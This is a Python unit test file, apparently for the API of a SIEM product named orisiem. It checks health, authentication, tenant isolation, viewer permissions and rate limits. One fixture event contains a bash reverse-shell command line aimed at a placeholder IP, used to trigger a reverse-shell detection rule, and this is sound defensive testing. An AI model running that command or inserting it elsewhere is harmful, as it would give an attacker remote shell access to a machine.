"""Testes da API (pulados se o extra `api` ou o httpx2 nao estiverem instalados).

O starlette.testclient atual exige o pacote httpx2; o import fica protegido
para que a suite da API seja pulada (e nao reprove o CI) quando faltar.
"""
from __future__ import annotations

import unittest
from pathlib import Path

try:
    from fastapi.testclient import TestClient
    _HAS = True
except Exception:  # ImportError ou RuntimeError (httpx2 ausente)
    TestClient = None  # type: ignore[assignment]
    _HAS = False

from orisiem.detect.engine import Engine
from orisiem.detect.rule import load_rules
from orisiem.pipeline import Pipeline
from orisiem.store import Store
from orisiem.tenancy import parse_api_keys

RULES = Path(__file__).resolve().parents[1] / "rules"
KEYS = parse_api_keys(
    "chave-admin-1:t1:admin;chave-viewer-1:t1:viewer;chave-outro-1:t2:admin")
# evento que casa com a regra critica proc-shell-reversa-001
alertante = '{"@timestamp":"2026-12-26T12:00:00Z","process":{"command_line":' \
            '"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"},' \
            '"user":{"name":"joao"}}'


@unittest.skipUnless(_HAS, "extra 'api' ou httpx2 nao instalado")
class TestApi(unittest.TestCase):
    """Fluxo HTTP com RBAC, isolamento por tenant e rate limit."""

    def setUp(self):
        """Cria app, store em memoria e cliente de teste."""
        from orisiem.api import create_app
        self.store = Store()
        self.client = TestClient(create_app(Pipeline(Engine(load_rules([RULES])),
                                                     self.store), self.store, KEYS))

    def test_healthz(self):
        """Endpoint de saude responde 200 sem autenticacao."""
        self.assertEqual(self.client.get("/healthz").status_code, 200)

    def test_chave_invalida(self):
        """Chave desconhecida recebe 401."""
        response = self.client.get("/v1/alerts", headers={"X-API-Key": "nao-existe"})
        self.assertEqual(response.status_code, 401)

    def test_ingest_e_isolamento(self):
        """Ingestao gera alerta e outro tenant nao enxerga o alerta."""
        response = self.client.post("/v1/ingest", json={"records": [alertante]},
                                    headers={"X-API-Key": "chave-admin-1"})
        self.assertEqual(response.status_code, 200)
        self.assertGreaterEqual(len(response.json()["alerts"]), 1)
        outro = self.client.get("/v1/alerts", headers={"X-API-Key": "chave-outro-1"})
        self.assertEqual(outro.json()["items"], [])

    def test_viewer_nao_cria_caso(self):
        """Viewer recebe 403 ao tentar criar caso."""
        response = self.client.post("/v1/cases", json={"title": "Caso teste"},
                                    headers={"X-API-Key": "chave-viewer-1"})
        self.assertEqual(response.status_code, 403)

    def test_rate_limit_por_chave(self):
        """Com limite configurado, a terceira chamada da mesma chave recebe 429."""
        from orisiem.api import create_app
        store = Store()
        client = TestClient(create_app(Pipeline(Engine(load_rules([RULES])), store),
                                       store, KEYS, rate_limit_per_minute=2))
        headers = {"X-API-Key": "chave-admin-1"}
        self.assertEqual(client.get("/v1/alerts", headers=headers).status_code, 200)
        self.assertEqual(client.get("/v1/alerts", headers=headers).status_code, 200)
        self.assertEqual(client.get("/v1/alerts", headers=headers).status_code, 429)


if __name__ == "__main__":
    unittest.main()
